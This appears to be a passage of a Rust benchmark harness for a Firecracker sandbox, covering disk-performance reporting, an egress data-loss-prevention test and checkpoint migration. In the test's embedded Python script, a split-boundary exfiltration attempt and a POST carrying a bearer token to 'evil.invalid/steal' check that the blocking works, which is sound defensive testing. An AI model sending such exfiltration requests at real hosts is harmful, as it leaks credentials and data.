        let mean_uploaded_bytes = uploaded_byte_samples.iter().sum::<u64>() as f64
            / uploaded_byte_samples.len().max(1) as f64;
        let storm_attach_samples: Vec<f64> = committed.iter().map(|(_, a, _, _, _)| *a).collect();
        let storm_commit_samples: Vec<f64> = committed.iter().map(|(_, _, c, _, _)| *c).collect();

        let report = json!({
            "pass": true,
            "tree_file_count": total_files,
            "guest_verified_src_files": guest_src_files,
            "one_time_ingest_10k_ms": round2(ingest_10k_ms),
            "empty_scratch_ms": round2(empty_scratch_ms),
            "cold_demand_paged_attach_ms": round2(cold_demand_paged_attach_ms),
            "cold_attach_remote_chunks_fetched": cold_attach_remote_chunks,
            "cold_attach_remote_bytes_fetched": cold_attach_remote_bytes,
            "cold_attach_pct_of_16gib_source": round4(
                100.0 * (cold_attach_remote_bytes as f64)
                    / (engine.config().source_size_bytes as f64)
            ),
            "iterations": iters,
            "edit_attach_latency": LatencyStats::from_samples(attach_samples),
            "edit_handoff_latency": LatencyStats::from_samples(handoff_samples),
            "edit_commit_latency": LatencyStats::from_samples(commit_samples),
            "mean_source_dirty_chunks": round2(mean_dirty_chunks),
            "mean_source_uploaded_bytes": round2(mean_uploaded_bytes),
            "inode_cache_build_ms": round2(inode_cache_build_ms),
            "zero_vm_read_small_ms": round2(zero_vm_read_small_ms),
            "zero_vm_read_100mib_ms": round2(zero_vm_read_100m_ms),
            "zero_vm_fast_diff_cold_ms": round2(diff_cold_ms),
            "zero_vm_fast_diff_warm_ms": round2(diff_warm_ms),
            "zero_vm_fast_diff_paths": diff_paths,
            "zero_vm_grep_10k_ms": round2(zero_vm_grep_10k_ms),
            "zero_vm_grep_10k_matches": grep_matches.len(),
            "parallel_vms": n_forks,
            "total_o1_fork_ms": round2(total_fork_ms),
            "per_fork_ms": round2(total_fork_ms / n_forks as f64),
            "storm_wall_ms": round2(storm_wall_ms),
            "storm_attach_latency": LatencyStats::from_samples(storm_attach_samples),
            "storm_commit_latency": LatencyStats::from_samples(storm_commit_samples),
            "ublkd_shared_ram_hits_delta": ublk_ram_hits_delta,
            "zero_cross_slot_bleed_verified": true,
        });
        eprintln!(
            "[E4] PASS: 10k-file cold demand-paged attach={:.1}ms ({} chunks from GCS), edit attach p50={}ms, commit p50={}ms, Zero-VM grep 10k={:.1}ms, {}x CoW fork storm={:.1}ms ({:.2}ms/fork)",
            cold_demand_paged_attach_ms,
            cold_attach_remote_chunks,
            report["edit_attach_latency"]["p50_ms"],
            report["edit_commit_latency"]["p50_ms"],
            zero_vm_grep_10k_ms,
            n_forks,
            storm_wall_ms,
            total_fork_ms / n_forks as f64
        );
        Ok((report, cur_src, cur_scr))
    }

    // -----------------------------------------------------------------------
    // E5: Live Zero-TAP AF_VSOCK 20 MiB Real HTTPS POST + Split-Boundary DLP + Receipt
    // -----------------------------------------------------------------------
    struct BenchE5DlpHook {
        allowed_host: String,
        secret_placeholder: String,
        real_secret: String,
        forbidden_needle: Vec<u8>,
        upgrade_tls: bool,
        injected_count: AtomicU64,
        blocked_count: AtomicU64,
    }

    impl EgressRequestHook for BenchE5DlpHook {
        fn on_http_request(
            &self,
            _context: Option<&str>,
            req: &mut EgressHttpRequest,
        ) -> kelson_core::Result<()> {
            if req.target_host.eq_ignore_ascii_case(&self.allowed_host) {
                for (_, v) in &mut req.headers {
                    if v.contains(&self.secret_placeholder) {
                        *v = v.replace(&self.secret_placeholder, &self.real_secret);
                        self.injected_count.fetch_add(1, Ordering::Relaxed);
                    }
                }
                req.upgrade_tls = self.upgrade_tls;
            }
            if req
                .body
                .windows(self.forbidden_needle.len())
                .any(|w| w == self.forbidden_needle.as_slice())
            {
                self.blocked_count.fetch_add(1, Ordering::Relaxed);
                return Err(KelsonError::ApprovalRequired(
                    "E5 DLP blocked forbidden placeholder in buffered body".to_string(),
                ));
            }
            Ok(())
        }

        fn on_http_headers(
            &self,
            _context: Option<&str>,
            req: &mut EgressHttpHeaders,
        ) -> std::result::Result<BodyInspectionMode, EgressDeny> {
            if req.host.eq_ignore_ascii_case(&self.allowed_host) {
                for (_, v) in &mut req.headers {
                    if v.contains(&self.secret_placeholder) {
                        *v = v.replace(&self.secret_placeholder, &self.real_secret);
                        self.injected_count.fetch_add(1, Ordering::Relaxed);
                    }
                }
                req.upgrade_tls = self.upgrade_tls;
            } else if req
                .headers
                .iter()
                .any(|(_, v)| v.contains(&self.secret_placeholder))
            {
                self.blocked_count.fetch_add(1, Ordering::Relaxed);
                return Err(EgressDeny::DlpBlocked {
                    reason: "E5 DLP blocked secret header to unauthorized host".to_string(),
                });
            }
            Ok(BodyInspectionMode::StreamScanDlpOnly {
                blocked_needles: vec![self.forbidden_needle.clone()],
            })
        }

        fn on_stream_aborted(
            &self,
            _context: Option<&str>,
            _host: &str,
            _port: u16,
            _request_target: &str,
            deny: &EgressDeny,
            _matched_needle: Option<&[u8]>,
        ) {
            if matches!(deny, EgressDeny::DlpBlocked { .. }) {
                self.blocked_count.fetch_add(1, Ordering::Relaxed);
            }
        }
    }

    /// RAII drop guard ensuring E5 GCS test objects (e.g. 20 MiB upload payload) are deleted even
    /// when E5 fails early, bails on assertion, or is cancelled.
    struct GcsObjectCleanupGuard {
        store: Arc<dyn ObjectStore>,
        keys: Vec<String>,
    }

    impl Drop for GcsObjectCleanupGuard {
        fn drop(&mut self) {
            for key in &self.keys {
                let _ = self.store.delete(key);
            }
        }
    }

    /// RAII drop guard ensuring the E5 `rss_sampler` background thread is always signaled to stop
    /// and joined cleanly even if `exec_tiered` returns an error or is cancelled.
    struct RssSamplerGuard {
        stop_flag: Arc<AtomicBool>,
        handle: Option<std::thread::JoinHandle<()>>,
    }

    impl RssSamplerGuard {
        fn stop_and_join(&mut self) {
            self.stop_flag.store(true, Ordering::Relaxed);
            if let Some(handle) = self.handle.take() {
                let _ = handle.join();
            }
        }
    }

    impl Drop for RssSamplerGuard {
        fn drop(&mut self) {
            self.stop_and_join();
        }
    }

    async fn run_e5(
        args: &Args,
        engine: &FirecrackerTieredEngine,
        base_src: &TieredVolumeManifest,
        base_scr: &TieredVolumeManifest,
        work_dir: &Path,
    ) -> Result<Value> {
        let upload_mib = args.e5_upload_mib.clamp(16, 32);
        let upload_bytes = upload_mib * 1024 * 1024;
        eprintln!(
            "[E5] Running live Zero-TAP AF_VSOCK {upload_mib} MiB real HTTPS streaming upload + split-boundary DLP + RSS bound test..."
        );

        let mut gcs_exfil_key: Option<String> = None;
        let mut gcs_clean_key: Option<String> = None;
        let (clean_url, dlp_url, real_secret, gcs_mode) = if let Some(ref custom) = args.e5_url {
            (
                custom.clone(),
                custom.clone(),
                "sk-real-live-secret".to_string(),
                false,
            )
        } else if args.store_uri.trim().starts_with("gs://") {
            let (bucket, prefix_opt) = parse_gcs_uri(&args.store_uri)?;
            let run_tag = uuid::Uuid::now_v7().simple().to_string();
            let clean_rel = format!("e5/upload_{upload_mib}mib_{run_tag}.bin");
            let exfil_rel = format!("e5/exfil_split_{upload_mib}mib_{run_tag}.bin");
            let full_clean = match prefix_opt.as_deref() {
                Some(p) if !p.is_empty() => format!("{p}/{clean_rel}"),
                _ => clean_rel.clone(),
            };
            let full_exfil = match prefix_opt.as_deref() {
                Some(p) if !p.is_empty() => format!("{p}/{exfil_rel}"),
                _ => exfil_rel.clone(),
            };
            gcs_clean_key = Some(clean_rel);
            gcs_exfil_key = Some(exfil_rel);
            let token = fetch_gce_metadata_access_token().await?;
            let u_clean = format!(
                "https://storage.googleapis.com/upload/storage/v1/b/{bucket}/o?uploadType=media&name={full_clean}"
            );
            let u_dlp = format!(
                "https://storage.googleapis.com/upload/storage/v1/b/{bucket}/o?uploadType=media&name={full_exfil}"
            );
            (u_clean, u_dlp, token, true)
        } else {
            (
                "http://httpbin.org/post".to_string(),
                "http://httpbin.org/post".to_string(),
                "sk-real-live-secret".to_string(),
                false,
            )
        };

        // Ensure any uploaded E5 GCS objects are deleted on BOTH success and error/abort paths.
        let _gcs_cleanup_guard = if gcs_mode {
            let mut keys = Vec::new();
            if let Some(ref ck) = gcs_clean_key {
                keys.push(ck.clone());
            }
            if let Some(ref ek) = gcs_exfil_key {
                keys.push(ek.clone());
            }
            Some(GcsObjectCleanupGuard {
                store: Arc::clone(engine.object_store()),
                keys,
            })
        } else {
            None
        };

        let parsed = reqwest::Url::parse(&clean_url)
            .with_context(|| format!("invalid E5 URL '{clean_url}'"))?;
        let upgrade_tls = parsed.scheme() == "https";
        let host = parsed
            .host_str()
            .context("E5 URL missing host")?
            .to_string();
        let to_guest_http_url = |raw: &str| -> Result<String> {
            let u = reqwest::Url::parse(raw)?;
            let h = u.host_str().context("missing host")?;
            let p = u.port_or_known_default().unwrap_or(80);
            let pq = match u.query() {
                Some(q) => format!("{}?{q}", u.path()),
                None => u.path().to_string(),
            };
            if u.scheme() == "https" && p == 443 {
                Ok(format!("http://{h}{pq}"))
            } else if u.scheme() == "https" {
                Ok(format!("http://{h}:{p}{pq}"))
            } else {
                Ok(raw.to_string())
            }
        };
        let guest_clean_url = to_guest_http_url(&clean_url)?;
        let guest_dlp_url = to_guest_http_url(&dlp_url)?;

        let secret_ph = "kelson_ph_bench_secret_0001".to_string();
        let forbidden_ph = b"KELSON_FORBIDDEN_EXFIL_SPLIT_PH_".to_vec(); // 32 bytes
        let hook = Arc::new(BenchE5DlpHook {
            allowed_host: host.clone(),
            secret_placeholder: secret_ph.clone(),
            real_secret,
            forbidden_needle: forbidden_ph.clone(),
            upgrade_tls,
            injected_count: AtomicU64::new(0),
            blocked_count: AtomicU64::new(0),
        });

        let egress_cfg = VsockEgressConfig {
            network: NetworkMode::EgressAllowlist,
            allowed_hosts: vec![host.clone()],
            hook: Some(Arc::clone(&hook) as Arc<dyn EgressRequestHook>),
            hook_context: Some("e5-bench".to_string()),
        };

        let sess = engine
            .attach_tiered(base_src, Some(base_scr), None, Some(egress_cfg))
            .await
            .context("E5 attach_tiered with VsockEgressConfig")?;

        let mut env = BTreeMap::new();
        env.insert("E5_CLEAN_URL".to_string(), guest_clean_url);
        env.insert("E5_DLP_URL".to_string(), guest_dlp_url);
        env.insert("E5_UPLOAD_BYTES".to_string(), upload_bytes.to_string());
        env.insert("E5_SECRET_PH".to_string(), secret_ph.clone());
        env.insert(
            "E5_FORBIDDEN_PH".to_string(),
            String::from_utf8(forbidden_ph.clone()).unwrap(),
        );

        let guest_script = r#"python3 - <<'PY'
import base64, http.client, json, os, subprocess, urllib.parse

# 5.0: Prove ZERO-TAP guest networking (`ip -o addr` has ONLY `lo`, 0 TAP/eth0!)
ip_out = subprocess.check_output(["ip", "-o", "addr"], text=True)
ifaces = sorted({line.split()[1] for line in ip_out.splitlines() if len(line.split()) >= 2})
assert ifaces == ["lo"], f"expected ONLY loopback interface ['lo'], got {ifaces}: {ip_out}"

proxy_url = os.environ.get("HTTP_PROXY") or os.environ.get("http_proxy")
assert proxy_url, "HTTP_PROXY missing in Firecracker guest!"
p = urllib.parse.urlparse(proxy_url)
proxy_host, proxy_port = p.hostname, p.port
auth_hdr = {}
if p.username:
    tok = base64.b64encode(f"{p.username}:{p.password or ''}".encode()).decode()
    auth_hdr["Proxy-Authorization"] = f"Basic {tok}"

clean_url = os.environ["E5_CLEAN_URL"]
dlp_url = os.environ["E5_DLP_URL"]
total_bytes = int(os.environ["E5_UPLOAD_BYTES"])
secret_ph = os.environ["E5_SECRET_PH"]
forbidden_ph = os.environ["E5_FORBIDDEN_PH"].encode()

def send_streaming(url, total_len, inject_forbidden_offset=None):
    conn = http.client.HTTPConnection(proxy_host, proxy_port, timeout=180)
    hdrs = {
        "Host": urllib.parse.urlparse(url).netloc,
        "Content-Type": "application/octet-stream",
        "Content-Length": str(total_len),
        "Authorization": f"Bearer {secret_ph}",
        **auth_hdr,
    }
    conn.putrequest("POST", url, skip_host=True)
    for k, v in hdrs.items():
        conn.putheader(k, v)
    conn.endheaders()
    chunk_sz = 65536
    sent = 0
    send_aborted = False
    try:
        while sent < total_len:
            n = min(chunk_sz, total_len - sent)
            buf = bytearray(b"A" * n)
            if inject_forbidden_offset is not None:
                start = max(sent, inject_forbidden_offset)
                end = min(sent + n, inject_forbidden_offset + len(forbidden_ph))
                if start < end:
                    buf[start - sent : end - sent] = forbidden_ph[start - inject_forbidden_offset : end - inject_forbidden_offset]
            try:
                conn.send(buf)
            except (BrokenPipeError, ConnectionResetError, OSError):
                send_aborted = True
                break
            sent += n
        try:
            resp = conn.getresponse()
            body = resp.read(4096)
            return resp.status, body.decode("utf-8", "replace"), sent, send_aborted
        except Exception as e:
            return (-1 if not send_aborted else 499), str(e), sent, send_aborted
    finally:
        conn.close()

# 5a: Clean streaming HTTPS upload (20 MiB = 5x over old 4 MiB 413 wall!)
status_clean, body_clean, sent_clean, _ = send_streaming(clean_url, total_bytes, None)
# 5b: Split-boundary prompt-injection DLP attack across 64 KiB boundary near EOF!
total_chunks = total_bytes // 65536
split_off = (total_chunks - 10) * 65536 - 16
status_dlp, body_dlp, sent_dlp, aborted_dlp = send_streaming(dlp_url, total_bytes, split_off)
# 5c: Unauthorized host must be rejected 403
status_unauth, _, _, _ = send_streaming("http://evil.invalid/steal", 64, None)

print(json.dumps({
    "guest_interfaces": ifaces,
    "zero_tap_verified": ifaces == ["lo"],
    "upload_bytes": total_bytes,
    "upload_clean_status": status_clean,
    "upload_clean_sent_bytes": sent_clean,
    "upload_clean_body_preview": body_clean[:384],
    "dlp_split_offset": split_off,
    "dlp_split_status": status_dlp,
    "dlp_split_sent_bytes": sent_dlp,
    "dlp_split_send_aborted": aborted_dlp,
    "dlp_split_detail": body_dlp[:256],
    "unauth_host_status": status_unauth,
}))
PY"#;

        // Sample host process VmRSS every 10 ms during streaming upload to prove bounded host memory!
        let (rss_before_kib, _) = read_self_rss_kib();
        let stop_flag = Arc::new(AtomicBool::new(false));
        let peak_rss_kib = Arc::new(AtomicU64::new(rss_before_kib));
        let stop_bg = Arc::clone(&stop_flag);
        let peak_bg = Arc::clone(&peak_rss_kib);
        let rss_sampler = std::thread::spawn(move || {
            while !stop_bg.load(Ordering::Relaxed) {
                let (cur, _) = read_self_rss_kib();
                peak_bg.fetch_max(cur, Ordering::Relaxed);
                std::thread::sleep(Duration::from_millis(10));
            }
        });
        let mut rss_guard = RssSamplerGuard {
            stop_flag,
            handle: Some(rss_sampler),
        };

        let t_e5 = Instant::now();
        let res = sess
            .exec_tiered(guest_script, None, env, Some(240_000))
            .await?;
        let e5_ms = t_e5.elapsed().as_secs_f64() * 1000.0;

        rss_guard.stop_and_join();
        let (rss_after_kib, hwm_kib) = read_self_rss_kib();
        let rss_peak_kib = peak_rss_kib.load(Ordering::Relaxed);
        let rss_delta_kib = rss_peak_kib.saturating_sub(rss_before_kib);

        sess.release().await?;
        if res.exit_code != 0 {
            bail!(
                "E5 guest script failed (exit {}):\nstdout={}\nstderr={}",
                res.exit_code,
                res.stdout,
                res.stderr
            );
        }
        let parsed_out: Value = serde_json::from_str(res.stdout.trim())
            .with_context(|| format!("parse E5 guest JSON: {}", res.stdout))?;

        let upload_status = parsed_out["upload_clean_status"].as_i64().unwrap_or(-1);
        let dlp_status = parsed_out["dlp_split_status"].as_i64().unwrap_or(200);
        let unauth_status = parsed_out["unauth_host_status"].as_i64().unwrap_or(200);
        let injected = hook.injected_count.load(Ordering::Relaxed);
        let blocked = hook.blocked_count.load(Ordering::Relaxed);

        if !(200..300).contains(&upload_status) {
            bail!(
                "E5 FAILED: {upload_mib} MiB HTTPS upload returned HTTP {upload_status} (expected 200): {parsed_out}"
            );
        }
        if (200..300).contains(&dlp_status) || blocked < 1 {
            bail!(
                "E5 FAILED: split-boundary {upload_mib} MiB DLP exfiltration was NOT blocked! status={dlp_status} blocked={blocked} out={parsed_out}"
            );
        }
        if unauth_status != 403 {
            bail!("E5 FAILED: unauthorized host expected 403, got {unauth_status}");
        }
        if injected < 1 {
            bail!("E5 FAILED: expected secret header injection count >= 1, got {injected}");
        }

        // In real GCS mode, prove: (a) clean 20 MiB object landed with exact size; (b) aborted DLP object DOES NOT EXIST (0 bytes leaked)!
        let mut gcs_clean_verified_bytes: Option<u64> = None;
        let mut gcs_exfil_object_absent: Option<bool> = None;
        if gcs_mode {
            if let Some(ref ck) = gcs_clean_key {
                let listed = engine.object_store().list_prefix(ck)?;
                let meta = listed.into_iter().find(|m| m.key == *ck).with_context(|| {
                    format!("E5 clean 20 MiB GCS object missing after 200 OK: {ck}")
                })?;
                if meta.size != upload_bytes {
                    bail!(
                        "E5 GCS clean object size mismatch: expected {upload_bytes}, got {}",
                        meta.size
                    );
                }
                gcs_clean_verified_bytes = Some(meta.size as u64);
            }
            if let Some(ref ek) = gcs_exfil_key {
                let exists = engine.object_store().exists(ek)?;
                if exists {
                    bail!("E5 FAILED: aborted DLP object unexpectedly exists in GCS ({ek})!");
                }
                gcs_exfil_object_absent = Some(true);
            }
        }

        // Issue & offline-verify Ed25519+BLAKE3 SignedExecutionReceipt carrying egress audit fields!
        let rcpt_store = ReceiptStore::open(work_dir.join("e5-receipts"))?;
        let signed = rcpt_store.issue_and_store(ExecutionReceiptV1 {
            receipt_id: ExecutionReceiptV1::generate_receipt_id(),
            schema_version: RECEIPT_SCHEMA_VERSION.to_string(),
            timestamp_utc: Utc::now().to_rfc3339(),
            workspace_id: "bench-e5".to_string(),
            branch: "main".to_string(),
            pre_commit_id: base_src.version_id.0.clone(),
            post_commit_id: base_src.version_id.0.clone(),
            pre_volume_manifest: Some(base_src.version_id.0.clone()),
            post_volume_manifest: Some(base_src.version_id.0.clone()),
            command_blake3: ExecutionReceiptV1::command_digest("e5_streaming_20mib_https_dlp"),
            exit_code: 0,
            changed_files: Vec::new(),
            egress_audit_root: Some(blake3_hex(
                format!("e5:{host}:{blocked}:{injected}:{upload_bytes}").as_bytes(),
            )),
            egress_blocked_count: blocked,
            backend: "firecracker-tiered".to_string(),
        })?;
        let receipt_verified = verify_signed_receipt(&signed)?;
        if !receipt_verified {
            bail!("E5 FAILED: SignedExecutionReceipt offline verification failed");
        }

        let report = json!({
            "pass": true,
            "target_host": host,
            "upgrade_tls": upgrade_tls,
            "real_gcs_https_oauth_injection": gcs_mode,
            "guest_interfaces": parsed_out["guest_interfaces"],
            "zero_tap_verified": parsed_out["zero_tap_verified"],
            "duration_ms": round2(e5_ms),
            "upload_mib": upload_mib,
            "upload_bytes": upload_bytes,
            "upload_http_status": upload_status,
            "gcs_clean_object_verified_bytes": gcs_clean_verified_bytes,
            "secret_header_injections": injected,
            "dlp_split_offset": parsed_out["dlp_split_offset"],
            "dlp_split_boundary_status": dlp_status,
            "dlp_blocked_count": blocked,
            "gcs_exfil_object_absent_zero_leaked": gcs_exfil_object_absent,
            "unauthorized_host_status": unauth_status,
            "host_rss_before_kib": rss_before_kib,
            "host_rss_peak_kib": rss_peak_kib,
            "host_rss_after_kib": rss_after_kib,
            "host_rss_delta_kib": rss_delta_kib,
            "host_vm_hwm_kib": hwm_kib,
            "receipt_id": signed.receipt.receipt_id,
            "receipt_verified_offline": receipt_verified,
        });
        eprintln!(
            "[E5] PASS: Zero-TAP (only lo), {upload_mib} MiB HTTPS POST HTTP {upload_status} (real_gcs={gcs_mode}, RSS delta={} KiB), split-boundary DLP status={dlp_status} (blocked={blocked}, 0 bytes leaked), unauth=403, receipt={} verified",
            rss_delta_kib, signed.receipt.receipt_id
        );
        Ok(report)
    }

    // -----------------------------------------------------------------------
    // E6: Real Cross-Node Spot Evacuation (Host A -> Real GCS -> Clean Cold Host B)
    // -----------------------------------------------------------------------
    async fn run_e6_save(
        args: &Args,
        engine_a: &FirecrackerTieredEngine,
        base_src: &TieredVolumeManifest,
        base_scr: &TieredVolumeManifest,
    ) -> Result<Value> {
        eprintln!(
            "[E6-save] Launching stateful Python process on Host A and checkpointing '{}' to {}...",
            args.checkpoint_id, args.store_uri
        );
        let sess_a = engine_a
            .attach_tiered(base_src, Some(base_scr), None, None)
            .await
            .context("E6 Host A attach_tiered")?;

        let start_daemon = r#"set -eu
mkdir -p /workspace/node_modules
cat > /workspace/e6_counter.py <<'PY'
import os, time
pid = os.getpid()
with open("/workspace/e6_counter.pid", "w") as f:
    f.write(str(pid))
with open("/workspace/node_modules/e6_scratch_marker.txt", "w") as sf:
    sf.write(f"scratch-alive-{pid}\n")
i = 0
with open("/workspace/e6_ticks.log", "a", buffering=1) as log:
    while True:
        i += 1
        log.write(f"{pid}:{i}\n")
        time.sleep(0.05)
PY
setsid python3 /workspace/e6_counter.py </dev/null >/dev/null 2>&1 &
sleep 0.35
PID="$(cat /workspace/e6_counter.pid)"
LAST="$(tail -n 1 /workspace/e6_ticks.log)"
echo "PRE_PID=${PID} PRE_LAST=${LAST}"
"#;
        let pre = sess_a
            .exec_tiered(start_daemon, None, BTreeMap::new(), Some(30_000))
            .await?;
        if pre.exit_code != 0 {
            bail!("E6 Host A counter launch failed: {}", pre.stderr);
        }
        let pre_line = pre.stdout.trim().to_string();
        eprintln!("[E6-save] Pre-checkpoint state: {pre_line}");

        let cp_res = sess_a
            .checkpoint_to_store(&args.checkpoint_id, 1500)
            .await
            .context("E6 checkpoint_to_store")?;
        sess_a.release().await?;

        let non_zero_chunks =
            cp_res.mem_stats.deduped_template_chunks + cp_res.mem_stats.dirty_non_template_chunks;
        let template_dedup_pct = if non_zero_chunks > 0 {
            100.0 * (cp_res.mem_stats.deduped_template_chunks as f64) / (non_zero_chunks as f64)
        } else {
            0.0
        };

        let report = json!({
            "pass": true,
            "checkpoint_id": cp_res.manifest.checkpoint_id,
            "pre_state": pre_line,
            "checkpoint_ms": round2(cp_res.checkpoint_ms),
            "fs_quiesced": cp_res.manifest.fs_quiesced,
            "total_mem_bytes": cp_res.mem_stats.total_bytes,
            "zero_chunks_skipped": cp_res.mem_stats.zero_chunks_skipped,
            "deduped_template_chunks": cp_res.mem_stats.deduped_template_chunks,
            "template_dedup_pct_of_nonzero_ram": round2(template_dedup_pct),
            "uploaded_mem_chunks": cp_res.mem_stats.uploaded_chunks,
            "uploaded_mem_bytes": cp_res.mem_stats.uploaded_bytes,
            "mem_scan_ms": round2(cp_res.mem_stats.scan_ms),
            "mem_upload_ms": round2(cp_res.mem_stats.upload_ms),
            "source_dirty_chunks": cp_res.source_dirty_chunks,
            "scratch_dirty_chunks": cp_res.scratch_dirty_chunks,
            "cpu_template": cp_res.manifest.cpu_template,
            "source_manifest_version": cp_res.manifest.source_manifest_version.0,
            "scratch_manifest_version": cp_res.manifest.scratch_manifest_version.as_ref().map(|v| v.0.clone()),
        });
        eprintln!(
            "[E6-save] PASS: checkpoint_ms={:.1}ms, fs_quiesced={}, deduped_template_chunks={} ({:.1}%), uploaded_mem_bytes={}",
            cp_res.checkpoint_ms,
            cp_res.manifest.fs_quiesced,
            cp_res.mem_stats.deduped_template_chunks,
            template_dedup_pct,
            cp_res.mem_stats.uploaded_bytes
        );
        Ok(report)
    }

    async fn run_e6_resume(args: &Args, work_dir_b: &Path) -> Result<Value> {
        eprintln!(
            "[E6-resume] Booting COLD Host B (warm_template_on_start=false, empty NVMe cache) and resuming '{}' from {}...",
            args.checkpoint_id, args.store_uri
        );
        if work_dir_b.exists() {
            let _ = fs::remove_dir_all(work_dir_b);
        }
        fs::create_dir_all(work_dir_b)?;

        let cfg_b = make_engine_config(args, work_dir_b.to_path_buf(), 1, false);
        let logical_volumes_bytes = cfg_b
            .source_size_bytes
            .saturating_add(cfg_b.scratch_size_bytes);
        let t_engine_start = Instant::now();
        let engine_b = FirecrackerTieredEngine::start(cfg_b)
            .await
            .context("E6 cold Host B engine start")?;
        let cold_engine_start_ms = t_engine_start.elapsed().as_secs_f64() * 1000.0;

        let nic_rx_before = read_host_nic_rx_bytes();
        let t_resume = Instant::now();
        let sess_b = engine_b
            .resume_from_store_with_options(&args.checkpoint_id, None, false)
            .await
            .context("E6 Host B resume_from_store_with_options")?;
        let resume_total_ms = t_resume.elapsed().as_secs_f64() * 1000.0;
        let restore_stats = sess_b.restore_stats().cloned();

        let verify_cmd = r#"set -eu
PID="$(cat /workspace/e6_counter.pid)"
kill -0 "$PID"
BEFORE="$(tail -n 1 /workspace/e6_ticks.log)"
sleep 0.30
AFTER="$(tail -n 1 /workspace/e6_ticks.log)"
SCR="$(cat /workspace/node_modules/e6_scratch_marker.txt)"
echo "POST_PID=${PID} BEFORE=${BEFORE} AFTER=${AFTER} SCR=${SCR}"
python3 - "$BEFORE" "$AFTER" "$PID" <<'PY'
import sys
b_pid, b_cnt = sys.argv[1].split(":")
a_pid, a_cnt = sys.argv[2].split(":")
pid = sys.argv[3]
assert b_pid == pid and a_pid == pid, f"PID mismatch: {b_pid}, {a_pid}, {pid}"
assert int(a_cnt) > int(b_cnt), f"counter did not advance after resume: {b_cnt} -> {a_cnt}"
PY
"#;
        let t_exec = Instant::now();
        let v_res = sess_b
            .exec_tiered(verify_cmd, None, BTreeMap::new(), Some(30_000))
            .await?;
        let first_exec_ms = t_exec.elapsed().as_secs_f64() * 1000.0;
        let nic_rx_after = read_host_nic_rx_bytes();
        let nic_rx_delta = nic_rx_after.saturating_sub(nic_rx_before);

        // Capture exact on-demand GCS volume bytes fetched by kelson-ublkd BEFORE release!
        let src_slot_stats = engine_b
            .ublk_client()
            .stats_tiered(Some(sess_b.source_slot()))?
            .stats_tiered
            .unwrap_or_default();
        let scr_slot_stats = engine_b
            .ublk_client()
            .stats_tiered(Some(sess_b.scratch_slot()))?
            .stats_tiered
            .unwrap_or_default();
        let ublk_cache_stats = engine_b.ublk_client().status()?.cache_stats;

        let post_line = v_res.stdout.trim().to_string();
        let post_commit = sess_b.commit_and_handoff(true).await?;
        sess_b.release().await?;
        drop(engine_b);

        if v_res.exit_code != 0 {
            bail!(
                "E6 Host B continuity check failed (exit {}):\nstdout={}\nstderr={}",
                v_res.exit_code,
                v_res.stdout,
                v_res.stderr
            );
        }

        let source_remote_chunks = src_slot_stats.remote_read_misses;
        let scratch_remote_chunks = scr_slot_stats.remote_read_misses;
        let total_volume_remote_chunks = source_remote_chunks + scratch_remote_chunks;
        let volume_bytes_fetched_on_demand = total_volume_remote_chunks * (CHUNK_SIZE as u64);
        let volume_fetched_pct =
            100.0 * (volume_bytes_fetched_on_demand as f64) / (logical_volumes_bytes as f64);
        let nic_rx_pct_of_logical = 100.0 * (nic_rx_delta as f64) / (logical_volumes_bytes as f64);

        if volume_fetched_pct >= 5.0 {
            bail!(
                "E6 FAILED: on-demand volume bytes fetched ({volume_fetched_pct:.3}%) exceeded 5% of logical volumes!"
            );
        }

        let report = json!({
            "pass": true,
            "checkpoint_id": args.checkpoint_id,
            "cold_engine_start_ms": round2(cold_engine_start_ms),
            "cold_node_b_resume_ms": round2(resume_total_ms),
            "first_exec_ms": round2(first_exec_ms),
            "post_state": post_line,
            "restore_stats": restore_stats,
            "source_remote_chunks_fetched": source_remote_chunks,
            "scratch_remote_chunks_fetched": scratch_remote_chunks,
            "volume_bytes_fetched_on_demand": volume_bytes_fetched_on_demand,
            "logical_volumes_bytes": logical_volumes_bytes,
            "volume_bytes_fetched_pct_of_logical": round4(volume_fetched_pct),
            "host_nic_rx_bytes_delta": nic_rx_delta,
            "host_nic_rx_pct_of_logical": round4(nic_rx_pct_of_logical),
            "ublkd_cache_stats": ublk_cache_stats,
            "post_resume_commit_ms": round2(post_commit.commit_ms),
            "live_pid_and_monotonic_counter_verified": true,
        });
        eprintln!(
            "[E6-resume] PASS: cold Host B TTFC={:.1}ms, volume fetched on-demand={} B ({:.4}% of 48 GiB < 5%), host NIC RX={} B ({:.4}%), live PID verified ({post_line})",
            resume_total_ms,
            volume_bytes_fetched_on_demand,
            volume_fetched_pct,
            nic_rx_delta,
            nic_rx_pct_of_logical
        );
        Ok(report)
    }

    pub async fn run() -> Result<()> {
        let args = Args::parse();
        if !has_kvm() {
            bail!(
                "/dev/kvm is not available on this host; kelson-bench requires Linux KVM + ublk_drv"
            );
        }
        fs::create_dir_all(&args.work_dir)?;

        let suite = args.suite.trim().to_ascii_lowercase();
        let mut results = serde_json::Map::new();
        results.insert("store_uri".to_string(), json!(args.store_uri));
        results.insert("suite".to_string(), json!(suite));
        results.insert("timestamp_utc".to_string(), json!(Utc::now().to_rfc3339()));

        if suite == "e6-resume" {
            let e6_res = run_e6_resume(&args, &args.work_dir.join("node-b")).await?;
            results.insert("e6_resume".to_string(), e6_res);
            write_output(&args.output, &Value::Object(results))?;
            return Ok(());
        }

        let slots_needed = if suite == "all" || suite == "host-a" || suite == "e4" {
            args.slot_pairs.max(2)
        } else {
            1
        };
        let eng_cfg = make_engine_config(&args, args.work_dir.join("node-a"), slots_needed, true);
        let t_start = Instant::now();
        let engine = Arc::new(
            FirecrackerTieredEngine::start(eng_cfg)
                .await
                .context("FirecrackerTieredEngine::start failed")?,
        );
        let engine_boot_ms = t_start.elapsed().as_secs_f64() * 1000.0;
        results.insert(
            "engine_template_warm_ms".to_string(),
            json!(round2(engine_boot_ms)),
        );

        let mut cur_src: Option<TieredVolumeManifest> = None;
        let mut cur_scr: Option<TieredVolumeManifest> = None;

        if suite == "all" || suite == "host-a" || suite == "e1" {
            let (e1_rep, src_m, scr_m) = run_e1(&args, &engine, &args.work_dir).await?;
            results.insert("e1_rust_prunefs_incremental".to_string(), e1_rep);
            cur_src = Some(src_m);
            cur_scr = Some(scr_m);
        }

        // Seed lightweight fallback pair if running standalone suites without E1.
        let ensure_seed = |cur_src: &mut Option<TieredVolumeManifest>,
                           cur_scr: &mut Option<TieredVolumeManifest>|
         -> Result<(TieredVolumeManifest, TieredVolumeManifest)> {
            if let (Some(s), Some(c)) = (cur_src.as_ref(), cur_scr.as_ref()) {
                return Ok((s.clone(), c.clone()));
            }
            let seed_dir = args.work_dir.join("seed-repo");
